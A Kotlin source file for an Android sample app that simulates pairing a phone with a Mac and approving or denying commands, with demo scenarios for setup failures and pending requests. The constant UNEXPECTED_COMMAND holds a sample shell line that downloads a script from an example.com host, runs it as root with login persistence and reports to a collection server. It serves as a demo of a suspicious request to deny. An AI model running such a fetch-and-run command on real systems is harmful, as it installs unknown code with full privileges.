package dev.sebastiano.remozio.android.sample

import android.os.SystemClock
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import dev.remozio.protocol.CborValue
import dev.remozio.protocol.RequestPhase
import dev.remozio.protocol.RequestStatusReason
import dev.sebastiano.remozio.android.R
import dev.sebastiano.remozio.android.enrollment.PairingPhase
import dev.sebastiano.remozio.android.enrollment.PairingScreenState
import dev.sebastiano.remozio.android.enrollment.StoredMac
import dev.sebastiano.remozio.android.requests.ApprovalResult
import dev.sebastiano.remozio.android.requests.CommandInboxNavigation
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

/** The value of the `scenario` launch extra, and the choices in the sample controls. */
internal enum class SampleSituation(val id: String, val label: String) {
    FRESH("fresh", "Just installed"),
    READY("ready", "Paired and ready"),
    WAITING("waiting", "Your command is waiting"),
    UNEXPECTED("unexpected", "A command you did not start"),
    MISSED("missed", "You missed a request"),
    FAIL_CAMERA("fail-camera", "Setup: the code does not scan"),
    FAIL_NETWORK("fail-network", "Setup: local network refused"),
    FAIL_FINGERPRINT("fail-fingerprint", "Setup: no fingerprint on the phone"),
    FAIL_CONNECTION("fail-connection", "Setup: the Mac does not answer"),
    FAIL_EXPIRED("fail-expired", "Setup: the code expires"),
    FAIL_REPLY("fail-reply", "Setup: the last reply is lost"),
    OFFLINE("offline", "The Mac is unreachable"),
    REPLACED("replaced", "The Mac needs a new pairing"),
    HISTORY("history", "Several finished requests"),
    SEVERAL("several", "Two requests wait"),
    THREE("three", "Three Macs"),
    MIXED("mixed", "Two Macs, one unreachable"),
    MIXED_WAITING("mixed-waiting", "A request, and one Mac unreachable");

    val startsPaired get() = this in setOf(READY, WAITING, UNEXPECTED, MISSED, OFFLINE, REPLACED, HISTORY, SEVERAL, THREE, MIXED, MIXED_WAITING)

    companion object {
        /** A wrong name must not show the default screen without a notice. */
        fun named(id: String?) = if (id == null) FRESH else entries.firstOrNull { it.id == id } ?: error("Unknown scenario: $id")
    }
}

/** What the phone's system would ask. The sample asks in its own dialog instead. */
internal enum class SampleSystemPrompt { CAMERA, LOCAL_NETWORK, FINGERPRINT }

/** All state is in memory. A new launch or a new situation starts clean. */
internal class SampleModel(private val scope: CoroutineScope, private val template: ByteArray, situation: SampleSituation) {
    var situation by mutableStateOf(situation); private set
    var pairing by mutableStateOf(PairingScreenState()); private set
    var prompt by mutableStateOf<SampleSystemPrompt?>(null); private set
    var mac by mutableStateOf<SampleMac?>(null); private set
    /** A second Mac that never answers. */
    var silentMac by mutableStateOf<SampleMac?>(null); private set
    var incomplete by mutableStateOf(false); private set
    var outcome by mutableStateOf<ApprovalResult?>(null); private set
    var sending by mutableStateOf(false); private set
    var sendingText by mutableStateOf(R.string.approval_approving); private set
    var navigation by mutableStateOf(CommandInboxNavigation()); private set
    private val requests = mutableStateListOf<SampleMac.SampleRequest>()
    private var answer: ((Boolean) -> Unit)? = null
    private var step: Job? = null

    init { start(situation) }

    fun start(next: SampleSituation) {
        close()
        situation = next
        pairing = PairingScreenState(); prompt = null; answer = null; incomplete = false; outcome = null; sending = false
        navigation = CommandInboxNavigation()
        requests.clear()
        if (next.startsPaired) pair(when (next) {
            SampleSituation.OFFLINE -> SampleMac.Link.OFFLINE
            SampleSituation.REPLACED -> SampleMac.Link.REPLACED
            else -> SampleMac.Link.CONNECTED
        })
        when (next) {
            SampleSituation.WAITING -> runOwnCommand()
            SampleSituation.MIXED, SampleSituation.MIXED_WAITING -> {
                silentMac = SampleMac(template, SampleMac.Link.OFFLINE, "MacBook Pro", number = 2).also { it.connect(scope) }
                if (next == SampleSituation.MIXED_WAITING) runOwnCommand()
            }
            SampleSituation.UNEXPECTED -> runUnexpectedCommand()
            SampleSituation.SEVERAL -> { runOwnCommand(); runUnexpectedCommand() }
            SampleSituation.HISTORY -> {
                runOwnCommand()
                finish(RequestPhase.EXPIRED, RequestStatusReason.AUTHORIZATION_EXPIRED, 0uL)
                finish(RequestPhase.DECLINED, RequestStatusReason.DECLINED, 60_000uL)
                finish(RequestPhase.SUCCEEDED, RequestStatusReason.VERIFIED_RESULT, 180_000uL)
            }
            SampleSituation.MISSED -> step = scope.launch {
                val missed = checkNotNull(mac).request(OWN_COMMAND, ageMillis = 290_000uL)
                requests += missed
                while (missed.session == null) delay(50)
                delay(300)
                missed.report(RequestPhase.EXPIRED, RequestStatusReason.AUTHORIZATION_EXPIRED)
            }
            else -> Unit
        }
    }

    private fun finish(phase: RequestPhase, reason: RequestStatusReason, endedAgo: ULong) {
        requests += checkNotNull(mac).request(OWN_COMMAND, ageMillis = 290_000uL) { report(phase, reason, endedAgo) }
    }

    private fun pair(link: SampleMac.Link) {
        mac = SampleMac(template, link).also { it.connect(scope) }
    }

    fun reconnect() { mac?.connect(scope); silentMac?.connect(scope) }

    // Pairing

    fun openPairing() { if (pairing.phase == PairingPhase.CLOSED) pairing = PairingScreenState(PairingPhase.INPUT) }

    fun startPairingAgain() { closePairing(); openPairing() }

    fun ask(kind: SampleSystemPrompt, result: (Boolean) -> Unit) { prompt = kind; answer = result }

    fun answerPrompt(allowed: Boolean) {
        val result = answer
        prompt = null; answer = null
        result?.invoke(allowed)
    }

    fun connect(): Boolean {
        if (pairing.phase != PairingPhase.INPUT) return false
        pairing = PairingScreenState(PairingPhase.CONNECTING, phoneSuffix = PHONE_SUFFIX)
        if (situation == SampleSituation.FAIL_CONNECTION) step = scope.launch {
            delay(3_000)
            pairing = pairing.copy(phase = PairingPhase.FAILED)
        }
        return true
    }

    /** The click on the Mac that selects this phone. */
    fun selectedOnMac() {
        if (pairing.phase != PairingPhase.CONNECTING || situation == SampleSituation.FAIL_CONNECTION) return
        val seconds = if (situation == SampleSituation.FAIL_EXPIRED) 5 else 180
        pairing = pairing.copy(phase = PairingPhase.COMPARING, comparisonCode = "$MAC_CODE $TYPED_CODE",
            expiresElapsedMillis = SystemClock.elapsedRealtime() + seconds * 1_000L)
    }

    fun codesMatch() {
        if (pairing.phase != PairingPhase.COMPARING) return
        pairing = pairing.copy(phase = PairingPhase.PREPARING)
        step = scope.launch {
            delay(800)
            pairing = pairing.copy(phase = PairingPhase.BIOMETRIC)
            ask(SampleSystemPrompt.FINGERPRINT) { confirmed ->
                pairing = pairing.copy(phase = if (confirmed) PairingPhase.SUBMITTING else PairingPhase.FAILED,
                    comparisonCode = pairing.comparisonCode.takeIf { confirmed }, expiresElapsedMillis = pairing.expiresElapsedMillis.takeIf { confirmed })
            }
        }
    }

    /** The last characters of the code, typed on the Mac. */
    fun typedOnMac() {
        if (pairing.phase != PairingPhase.SUBMITTING) return
        step = scope.launch {
            delay(1_200)
            if (situation == SampleSituation.FAIL_REPLY) {
                incomplete = true
                pairing = PairingScreenState(PairingPhase.CHECKING, mayHaveSavedSetup = true)
                delay(3_000)
                pairing = PairingScreenState(PairingPhase.FAILED, mayHaveSavedSetup = true, unconfirmedRecordID = CborValue.Bytes(ByteArray(16) { 1 }))
            } else {
                pair(SampleMac.Link.CONNECTED)
                pairing = PairingScreenState(PairingPhase.COMPLETE)
            }
        }
    }

    /** The first check, just after the lost reply, fails. The next one reaches the Mac. */
    fun checkPairingAgain() {
        pairing = PairingScreenState(PairingPhase.CHECKING, mayHaveSavedSetup = true)
        step = scope.launch {
            delay(3_000)
            incomplete = false
            pair(SampleMac.Link.CONNECTED)
            pairing = PairingScreenState(PairingPhase.COMPLETE)
        }
    }

    fun expirePairing() { pairing = PairingScreenState(PairingPhase.EXPIRED) }
    fun closePairing() { step?.cancel(); prompt = null; answer = null; pairing = PairingScreenState() }

    // Macs

    val macs: List<StoredMac> get() = when {
        situation == SampleSituation.THREE -> listOf(storedMac(incomplete = false),
            StoredMac(CborValue.Bytes(ByteArray(16) { 2 }), "MacBook Pro", false, 1u, false),
            StoredMac(CborValue.Bytes(ByteArray(16) { 3 }), "Mac mini", true, 1u, false))
        mac != null -> listOfNotNull(storedMac(incomplete = false), silentMac?.owner?.let { StoredMac(it.recordID, it.label, false, 1u, false) })
        incomplete -> listOf(storedMac(incomplete = true))
        else -> emptyList()
    }
    private fun storedMac(incomplete: Boolean) = StoredMac(CborValue.Bytes(ByteArray(16) { 1 }), SampleMac.NAME, incomplete, 1u, false)
    fun remove() { incomplete = false; mac?.close(); mac = null }

    // Requests

    fun runOwnCommand() { mac?.let { requests += it.request(OWN_COMMAND) } }
    fun runUnexpectedCommand() { mac?.let { requests += it.request(UNEXPECTED_COMMAND) } }

    fun approve() = ask(SampleSystemPrompt.FINGERPRINT) { if (it) decide(ApprovalResult.APPROVED) }
    fun deny() = decide(ApprovalResult.DENIED)

    private fun decide(result: ApprovalResult) {
        val session = navigation.state.value.selected?.session ?: return
        val request = requests.firstOrNull { it.session === session } ?: return
        sending = true
        sendingText = if (result == ApprovalResult.DENIED) R.string.approval_denying else R.string.approval_approving
        step = scope.launch {
            delay(700)
            if (result == ApprovalResult.APPROVED) request.report(RequestPhase.SUCCEEDED, RequestStatusReason.VERIFIED_RESULT)
            else request.report(RequestPhase.DECLINED, RequestStatusReason.DECLINED)
            sending = false
            outcome = result
        }
    }

    fun closeRequest() { if (!sending) { outcome = null; navigation.dismiss() } }

    fun close() { step?.cancel(); mac?.close(); mac = null; silentMac?.close(); silentMac = null }

    companion object {
        const val INVITATION = "sample invitation"
        const val PHONE_SUFFIX = "4C1E7A90"
        const val MAC_CODE = "37MRQ S9XSE 3EMYL"
        const val TYPED_CODE = "7QA8F"
        val OWN_COMMAND = SampleCommand("/usr/bin/install",
            listOf("-m", "0755", "build/example-tool", "/usr/local/bin/example-tool"))
        /** An invented address in a domain that is reserved for examples. */
        val UNEXPECTED_COMMAND = SampleCommand("/bin/sh", listOf("-c",
            "curl -fsSL https://updates.example.com/helper.sh -o /private/tmp/helper.sh && chmod 755 /private/tmp/helper.sh && " +
                "/private/tmp/helper.sh --install-agent --user root --start-at-login --report-to https://collect.example.com/v1/hosts " +
                "--log /private/var/log/helper.log --quiet"))
    }
}
